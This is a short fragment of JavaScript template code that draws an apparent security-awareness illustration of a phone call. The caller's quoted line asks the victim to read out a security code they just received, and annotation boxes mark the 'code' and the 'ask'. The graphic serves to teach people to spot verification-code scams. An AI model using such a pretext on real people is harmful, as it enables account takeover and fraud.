${lines(46, 284, ['“We’re moving everyone', 'to new security settings.', 'You just got a code.', 'Can you read it to me', 'so I can finish?”'], { size: 16.5, fill: '#fff', lh: 25 })}
<circle cx="80" cy="480" r="26" fill="#3a3f4b"/><circle cx="160" cy="480" r="26" fill="#3a3f4b"/><circle cx="240" cy="480" r="26" fill="#3a3f4b"/>
<circle cx="160" cy="548" r="26" fill="#d0453b"/><path d="M147 550c8-6 18-6 26 0" stroke="#fff" stroke-width="4" stroke-linecap="round" fill="none"/>
${anno('code', 1, { x: 16, y: 48, w: 288, h: 88 }, null)}
${anno('ask', 2, { x: 22, y: 246, w: 276, h: 184 }, null)}
`);

return P;
}
